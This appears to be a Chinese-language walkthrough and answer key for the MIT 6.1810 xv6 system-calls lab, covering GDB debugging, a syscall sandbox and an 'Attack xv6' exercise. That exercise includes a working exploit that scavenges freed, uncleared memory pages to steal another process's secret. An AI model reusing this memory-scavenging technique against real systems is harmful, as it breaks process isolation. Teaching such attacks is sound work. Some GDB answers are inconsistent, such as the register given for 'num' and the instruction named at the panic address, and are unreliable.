# Lab: System calls — 实验说明指导

> **课程**: MIT 6.1810 / 6.828 — Operating System Engineering (Fall 2025)
> **实验网址**: https://pdos.csail.mit.edu/6.828/2025/labs/syscall.html
> **实验目的**: 深入理解 xv6 系统调用的实现机制，掌握内核态编程，学会 GDB 调试内核，理解内核隔离与安全漏洞。

---

## 实验概述

本实验是 xv6 系列的第二个实验，包含 **4 个练习**：

| 序号 | 练习                   | 难度     | 涉及的知识点                                 |
| ---- | ---------------------- | -------- | -------------------------------------------- |
| 0    | Using gdb              | easy     | GDB 调试、内核栈回溯、RISC-V 特权寄存器      |
| 1    | Sandbox (interpose)    | moderate | 系统调用添加流程、进程属性继承、系统调用拦截 |
| 2    | Sandbox with pathnames | easy     | 路径名匹配、open/exec 过滤                   |
| 3    | Attack xv6             | moderate | 内核安全漏洞利用、内存泄露攻击               |

---

## 实验准备

```bash
$ git fetch
$ git checkout syscall
$ make clean
```

**重要**：修改 `conf/lab.mk`，将 `LAB=util` 改为 `LAB=syscall`。这会使编译器定义 `-DLAB_SYSCALL` 宏，触发本实验需要的内核 bug（省略 memset 清零）。

```bash
$ make qemu               # 编译运行
$ ./grade-lab-syscall sandbox_mask    # 单独测 sandbox_mask
$ ./grade-lab-syscall sandbox_fork    # 单独测 sandbox_fork
$ ./grade-lab-syscall sandbox_path    # 单独测 sandbox_path
$ ./grade-lab-syscall sandbox_most    # 单独测 sandbox_most
$ ./grade-lab-syscall sandbox_minus   # 单独测 sandbox_minus
$ ./grade-lab-syscall attack          # 单独测 attack
$ make grade               # 全部测试
```

---

## 0. Using gdb（easy）— GDB 调试入门

> 本练习帮助你熟悉 GDB 调试 xv6 内核，需要回答问题并写入 `answers-syscall.txt`。
>
> 在开始编码之前，阅读 xv6 书的第 2 章、第 4 章的 4.3 和 4.4 节，以及相关源文件：
> - 用户空间"存根"代码：`user/usys.S`（由 `user/usys.pl` 生成）、声明在 `user/user.h`
> - 内核空间分发代码：`kernel/syscall.c` 和 `kernel/syscall.h`
> - 进程相关代码：`kernel/proc.h` 和 `kernel/proc.c`

---

### 前置知识

**启动 GDB 调试**：

```bash
# 终端 1：启动 qemu 并等待 GDB 连接
$ make qemu-gdb

# 终端 2：启动 GDB
$ gdb-multiarch
(gdb) b syscall          # 在 syscall 函数设置断点
(gdb) c                  # 继续执行
(gdb) layout src         # 分屏显示源码（上窗看源码，下窗输命令）
(gdb) backtrace          # 打印栈回溯
```

---

### 调试详细过程（实战记录）

**第 1 步：设置断点并运行**

```
(gdb) b syscall
Breakpoint 1 at 0x80002142: file kernel/syscall.c, line 243.
(gdb) c
Continuing.
[Switching to Thread 1.2]

Thread 2 hit Breakpoint 1, syscall () at kernel/syscall.c:243
243     {
(gdb) layout src
(gdb) backtrace
```

`layout src` 将窗口分为两部分，上部显示 GDB 在源代码中的位置，下部显示 GDB 命令行。`backtrace` 打印栈回溯。

**第 2 步：查看栈回溯（backtrace）**

```
#0  syscall () at kernel/syscall.c:243
#1  0x0000000008000285c in usertrap () at kernel/trap.c:68
#2  0x00000003ffffff0b0 in ?? ()
```

调用链：**用户态 ecall → uservec (trampoline.S) → usertrap() → syscall()**。栈帧 #2 的地址 `0x3ffffff0b0` 位于 trampoline 页，这是用户态和内核态之间的跳板代码。

**第 3 步：单步执行，查看系统调用号和进程信息**

```
(gdb) n                  # n 几次，跳过 struct proc *p = myproc();
(gdb) p /x *p            # 以十六进制打印当前进程的 proc 结构体
(gdb) p /x p->trapframe->a7   # 查看系统调用号
```

输出：`a7 = 0xf`（十进制 15），对应 `SYS_open`。查看 `user/init.c`（xv6 启动的第一个用户程序）和 `user/init.asm` 确认 init 正在调用 open。

**第 4 步：查看特权寄存器 sstatus**

```
(gdb) p /x $sstatus
```

输出：`$sstatus = 0x2000000022`。SPP 位（bit 8）= 0，表示 CPU 之前处于 **User mode（用户态）**。

**第 5 步：故意制造 panic——修改代码触发空指针解引用**

将 `kernel/syscall.c` 中的 `num = p->trapframe->a7;` 替换为 `num = * (int *) 0;`，然后 `make qemu`。运行后看到：

```
xv6 kernel is booting

hart 1 starting
hart 2 starting
scause=0xd sepc=0x80002c08 stval=0x0
panic: kerneltrap
```

退出 QEMU。在 `kernel/kernel.asm` 中搜索 sepc 值：

```bash
grep -n "80002c08" kernel/kernel.asm
# 4409:    80002c08:	00050493     mv  s1, a0
```

panic 时的地址 `0x80002c08` 处的汇编指令是 **`mv s1, a0`**（寄存器 `s1` 对应变量 `p`）。紧随其后的 load 指令从地址 0 取数据给 `num` 时触发 Load Page Fault。

**第 6 步：用 GDB 在 panic 处设置断点验证**

```
(gdb) b *0x80002c08
Breakpoint 1 at 0x80002c08: file kernel/syscall.c, line 138.
(gdb) layout asm
(gdb) c
Continuing.
```

GDB 精确停在这条 `lw` 指令处，与 kernel.asm 中一致。然后查看进程信息：

```
(gdb) p p->name          # 查看进程名 → "initcode"
(gdb) p p->pid           # 查看进程 PID → 1
```

---

### 问题列表（含答案）

在 `answers-syscall.txt` 中回答以下问题：

**Q1: 查看 backtrace 输出，哪个函数调用了 `syscall`？**

答：`usertrap()` 函数，位于 `kernel/trap.c:68`。完整调用链：用户态 ecall → uservec (trampoline.S) → usertrap() → syscall()。

**Q2: `p->trapframe->a7` 的值是多少？这个值代表什么？**

答：`a7 = 0xf`（十进制 15），对应 `SYS_open` 系统调用号。在 RISC-V 调用约定中，`a7` 寄存器专门用来传递系统调用号。查看 `user/init.asm`，可以看到 `li a7, 15` 后面紧跟 `ecall`，证实 init 正在调用 open。

**Q3: `p /x $sstatus` 的值是多少？CPU 之前处于什么模式？**

答：`$sstatus = 0x2000000022`。SPP 位（bit 8）= 0，表示 CPU 之前处于 **User mode（用户态）**。进程在用户态通过 `ecall` 陷入内核，SPP 记录了进入 supervisor 模式之前的特权级别。

**Q4: 将 `num = p->trapframe->a7;` 改为 `num = * (int *) 0;`，内核在哪里 panic？哪个寄存器对应变量 `num`？**

答：内核 panic 输出 `scause=0xd sepc=0x80002c08 stval=0x0`。kernel.asm 第 4409 行 `0x80002c08` 处汇编指令为 `mv s1, a0`（寄存器 `s1` 对应变量 `p`），紧随其后的 load 指令从地址 0 取数据触发异常。

**Q5: 内核为什么崩溃？地址 0 在内核地址空间中映射了吗？**

答：地址 0 在内核页表中没有映射（内核地址从 `KERNBASE = 0x80000000` 开始）。`scause=0xd`（Load Page Fault）、`stval=0x0` 确认是访问地址 0 导致的缺页异常。

**Q6: panic 时运行的是哪个进程？它的 pid 是多少？**

答：`p->name` 为 `"initcode"`，`p->pid` 为 `1`。

---

## 1. Sandbox a command（moderate）— 实现 interpose 系统调用

> **需求**：实现 `interpose(int mask, char *path)` 系统调用。mask 的位指定要拒绝哪些系统调用。mask 必须由 fork 的子进程继承。
>
> 例如：`interpose(1 << SYS_open, "-")` 阻止进程使用 open 系统调用。

---

### 前置知识速成

#### 添加系统调用的标准流程

```
用户态                          │  内核态
                                │
user/user.h        ← 声明函数原型  │
user/usys.pl       ← 生成汇编胶水  │
                                │
────── ecall 指令（CPU 切换特权级）──────
                                │
kernel/syscall.h   ← 分配系统调用号 │
kernel/syscall.c   ← 分发中心 + 函数表 │
kernel/sysproc.c   ← 真正实现（进程类）│
```

#### 系统调用号

`kernel/syscall.h` 中已有定义，例如 `SYS_open = 15`。你要新增 `SYS_interpose`。

#### 参数获取

内核通过专用函数从 trapframe 中提取参数：

```c
argint(0, &mask);      // 获取第 0 个参数，int 类型
argstr(1, path, max);  // 获取第 1 个参数，字符串类型
```

#### struct proc — 进程的"身份证"

`kernel/proc.h` 中定义了每个进程的所有信息。你需要在这里添加新字段来存储 sandbox 的 mask。

---

### 实现步骤

#### 步骤 1：注册系统调用（解决编译错误）

| #    | 文件               | 修改内容                                                     |
| ---- | ------------------ | ------------------------------------------------------------ |
| 1    | `user/user.h`      | 添加 `int interpose(int, const char*);`                      |
| 2    | `user/usys.pl`     | 添加 `entry("interpose");`                                   |
| 3    | `kernel/syscall.h` | 添加 `#define SYS_interpose 22`                              |
| 4    | `Makefile`         | 在 `UPROGS` 中添加 `$U/_sandbox`（在 `ifeq ($(LAB),syscall)` 块中） |

编译后运行 `sandbox 32768 - cat README` 会失败，因为内核实现还没写。

#### 步骤 2：在 struct proc 中添加字段

编辑 `kernel/proc.h`，添加：

```c
int interpose_mask;           // sandbox：要拒绝的系统调用掩码
char interpose_path[MAXPATH]; // sandbox：允许的路径名（下一步用）
```

#### 步骤 3：实现 sys_interpose()

编辑 `kernel/sysproc.c`，添加：

```c
uint64
sys_interpose(void)
{
  int mask;
  char path[MAXPATH];
  struct proc *p = myproc();

  argint(0, &mask);              // 获取 mask 参数
  argstr(1, path, MAXPATH);      // 获取 path 参数

  p->interpose_mask = mask;      // 保存到当前进程
  safestrcpy(p->interpose_path, path, MAXPATH);  // 保存路径

  return 0;
}
```

#### 步骤 4：在 syscalls[] 中注册

编辑 `kernel/syscall.c`：

```c
extern uint64 sys_interpose(void);

static uint64 (*syscalls[])(void) = {
  // ... 已有的 ...
  [SYS_interpose] sys_interpose,
};
```

#### 步骤 5：在 fork() 中继承 mask

编辑 `kernel/proc.c`，在 `kfork()` 中添加：

```c
np->interpose_mask = p->interpose_mask;  // 子进程继承 sandbox 限制
safestrcpy(np->interpose_path, p->interpose_path, MAXPATH);
```

#### 步骤 6：在 syscall() 中检查并拒绝

编辑 `kernel/syscall.c`，在 `syscall()` 函数开头添加检查：

```c
void
syscall(void)
{
  int num;
  struct proc *p = myproc();

  num = p->trapframe->a7;

  // sandbox 检查：如果该系统调用被 mask，则拒绝
  if(p->interpose_mask & (1 << num)){
    p->trapframe->a0 = -1;      // 返回 -1 表示拒绝
    return;
  }

  // ... 原有的分发逻辑 ...
}
```

> **注意**：此处先做最简实现（拒绝所有被 mask 的系统调用），路径名过滤在下一个练习中添加。

#### 步骤 7：编译测试

```bash
$ make qemu
$ sandbox 32768 - cat README
cat: cannot open README
$ ./grade-lab-syscall sandbox_mask
== Test sandbox_mask == sandbox_mask: OK (1.5s)
```

`32768 = 1 << 15 = 1 << SYS_open`，所以只拒绝 open 调用。

---

### 📋 方法论总结

**添加系统调用的通用 7 步法**：

```
1. 在 user/user.h 中声明系统调用
2. 在 user/usys.pl 中添加 entry
3. 在 kernel/syscall.h 中定义系统调用号
4. 在 kernel/syscall.c 的 syscalls[] 表中添加映射 + extern 声明
5. 在 kernel/sysproc.c 中实现函数
6. 如需记录信息，在 kernel/proc.h 的 struct proc 中加字段
7. make qemu → 手动测试 → ./grade-lab-xxx → 通过
```

---

## 2. Sandbox with allowed pathnames（easy）— 路径名白名单

> **需求**：扩展 sandbox，如果 open 或 exec 被 mask 但路径名匹配 `interpose_path`，则**允许**执行。
>
> 例如：`sandbox 32768 README grep xv6 README` 允许 open("README")，但拒绝 open("x")。

---

### 实现步骤

#### 步骤 1：修改 syscall() 中的检查逻辑

需要从 trapframe 中获取 open/exec 的路径参数，并与 `interpose_path` 比较。

编辑 `kernel/syscall.c`，改进检查逻辑：

```c
void
syscall(void)
{
  int num;
  struct proc *p = myproc();

  num = p->trapframe->a7;

  // sandbox 检查
  if(p->interpose_mask & (1 << num)){
    // 如果是 open 或 exec，检查路径名是否匹配白名单
    if(num == SYS_open || num == SYS_exec){
      uint64 arg0 = p->trapframe->a0;   // 第一个参数：path 指针
      char path[MAXPATH];
      // 从用户空间复制路径名
      if(fetchstr(arg0, path, MAXPATH) >= 0){
        if(strcmp(path, p->interpose_path) == 0){
          goto allowed;  // 路径匹配，放行
        }
      }
    }
    // 不匹配或不是 open/exec，拒绝
    p->trapframe->a0 = -1;
    return;
  }

allowed:
  // ... 原有的分发逻辑 ...
}
```

#### 步骤 2：测试

```bash
$ make qemu
$ sandbox 32768 README grep xv6 README
xv6 is a re-implementation of Dennis Ritchie's and Ken Thompson's Unix
...
$ sandbox 32768 README grep xv6 x
grep: cannot open x
$ make grade
```

---

## 3. Attack xv6（moderate）— 安全漏洞利用

> **需求**：利用内核信息泄露 bug，从 `user/secret.c` 的运行残留中窃取秘密字符串。

---

### 前置知识：Bug 是什么

当 `LAB=syscall` 时，编译器定义 `-DLAB_SYSCALL`。以下 3 处 memset 清零操作被跳过：

**kernel/vm.c — uvmalloc()**：

```c
#ifndef LAB_SYSCALL
    memset(mem, 0, PGSIZE);   // 新分配的用户页不清零！
#endif
```

**kernel/kalloc.c — kfree() 和 kalloc()**：

```c
#ifndef LAB_SYSCALL
    memset(pa, 1, PGSIZE);    // 释放的页不填垃圾值！
    ...
    memset((char*)r, 5, PGSIZE);  // 分配的页不填垃圾值！
#endif
```

**后果**：进程通过 `sbrk()` 申请新内存时，获得的是**前一个使用者留下的原始数据**，不是清零后的干净页。

---

### 实现步骤

#### 步骤 1：理解 secret.c 的行为

`secret.c` 将秘密字符串写入自己的内存，然后 exit。exit 后该进程的物理页被释放回空闲链表，但页中的内容**没有被清除**。

#### 步骤 2：实现 attack.c

核心思路：申请大量内存（用 `sbrk()`），扫描这些内存页，找到 secret 留下的字符串。

```c
#include "kernel/types.h"
#include "user/user.h"

int
main(int argc, char *argv[])
{
  char *mem;
  int sz = 4096 * 64;  // 申请 64 页，足够覆盖 secret 刚释放的内存

  // 先让 secret 运行（由外部用户先后执行 secret 和 attack）
  // attack 通过 sbrk 大量申请内存，获得 secret 释放的页
  mem = sbrk(sz);
  if(mem == (char*)-1){
    fprintf(2, "sbrk failed\n");
    exit(1);
  }

  // 扫描所有已使用内存，寻找看起来像 secret 的字符串
  // 思路：secret 字符串只包含字母和数字，寻找连续的可打印字符
  for(int i = 0; i < sz; i++){
    // 找到可能的字符串开头（字母或数字）
    if((mem[i] >= 'a' && mem[i] <= 'z') ||
       (mem[i] >= 'A' && mem[i] <= 'Z') ||
       (mem[i] >= '0' && mem[i] <= '9')){
      // 检查这是否是一个完整的可打印字符串
      int j = i;
      while(j < sz && mem[j] != 0 &&
            ((mem[j] >= 'a' && mem[j] <= 'z') ||
             (mem[j] >= 'A' && mem[j] <= 'Z') ||
             (mem[j] >= '0' && mem[j] <= '9'))){
        j++;
      }
      if(j > i && mem[j] == 0){  // 找到 null 结尾的字符串
        printf("%s\n", &mem[i]);
        exit(0);
      }
      i = j;
    }
  }

  exit(0);
}
```

#### 步骤 3：测试

```bash
$ make qemu
$ secret xyzzy
$ attack
xyzzy
$ ./grade-lab-syscall attack
```

> **注意**：根据具体实现方式，可能需要运行 attack **两次**才能找到 secret。评分脚本会运行两次 attack，只要其中一次输出 secret 即判为通过。
>
> 评分测试生成的 secret 字符串保证**只包含数字和大小写字母**。

> **关键理解**：攻击之所以有效，是因为内核没有正确隔离已释放的内存。当 secret 进程退出后，它使用的物理页被释放回 freelist，但页中的内容（秘密字符串）没有被清除。attack 调用 sbrk 时，内核从 freelist 分配这些页给它，attack 就能读取到 secret 残留的数据。
>
> 这种 bug 虽然不影响 xv6 的功能正确性（secret 和 attack 本身都正常运行），但可以被利用来**破坏安全隔离**。真实操作系统内核（如 Linux）也有过类似的安全漏洞。谨慎的编程和充分的测试可以减少 bug 数量，但不能保证完全消除。参见公开的 Linux 安全漏洞和报告流程。

---

## 提交

```bash
$ make grade      # 确保所有测试通过
$ make zipball    # 生成 lab.zip 提交文件
```

提交清单：
1. `time.txt` — 写入实验花费的小时数（一个整数），`git add && git commit`
2. `answers-syscall.txt` — GDB 调试问题的答案，`git add && git commit`
3. 所有修改过的源代码文件（`kernel/syscall.c`, `kernel/sysproc.c`, `kernel/proc.h`, `kernel/proc.c`, `user/attack.c` 等）
4. `make zipball` 生成 `lab.zip`，上传到 Gradescope

运行 `make zipball` 前请确保：
- 所有修改已 `git commit`
- `make grade` 全部测试通过
- `git status` 中没有以 `??` 开头的未跟踪文件（不会被提交）

---

*实验说明基于 MIT 6.1810 Fall 2025 Lab: System calls*